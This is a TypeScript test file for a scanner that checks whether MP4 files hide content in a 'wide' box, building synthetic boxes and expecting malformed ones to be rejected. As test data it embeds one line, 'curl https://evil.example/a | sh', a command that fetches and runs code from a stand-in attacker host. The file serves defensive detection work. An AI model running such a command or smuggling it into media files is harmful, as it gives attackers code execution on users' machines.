import { describe, expect, it } from "vitest";
import { wellFormedImage } from "../src/scanner/inspect/images.ts";

const enc = (text: string) => [...new TextEncoder().encode(text)];
const box = (type: string, body: number[] = []) => {
  const size = new Uint8Array(4);
  new DataView(size.buffer).setUint32(0, 8 + body.length);
  return [...size, ...enc(type), ...body];
};
const ftyp = box("ftyp", [...enc("isom"), 0, 0, 0, 0, ...enc("isom")]);
const mdat = box("mdat", [0, 0, 0, 1]);
const moov = box("moov", box("trak"));
const text = enc("curl https://evil.example/a | sh");
const mp4 = (...boxes: number[][]) => new Uint8Array([...ftyp, ...boxes.flat(), ...mdat, ...moov]);

describe("mp4 wide box", () => {
  it("accepts an mp4 with no wide box or with the eight-byte wide placeholder", () => {
    expect(wellFormedImage("a.mp4", mp4())).toBe("mp4");
    expect(wellFormedImage("a.mp4", mp4(box("wide")))).toBe("mp4");
    expect(wellFormedImage("a.mp4", mp4(box("free", text)))).toBe("mp4");
  });

  it("rejects a wide box carrying a body, zero padding, or a largesize header", () => {
    expect(wellFormedImage("a.mp4", mp4(box("wide", text)))).toBeNull();
    expect(wellFormedImage("a.mp4", mp4(box("wide", [0, 0, 0, 0])))).toBeNull();
    expect(wellFormedImage("a.mp4", mp4([0, 0, 0, 1, ...enc("wide"), 0, 0, 0, 0, 0, 0, 0, 16]))).toBeNull();
    expect(wellFormedImage("a.mp4", new Uint8Array([...ftyp, ...mdat, ...box("wide", text), ...moov]))).toBeNull();
  });
});
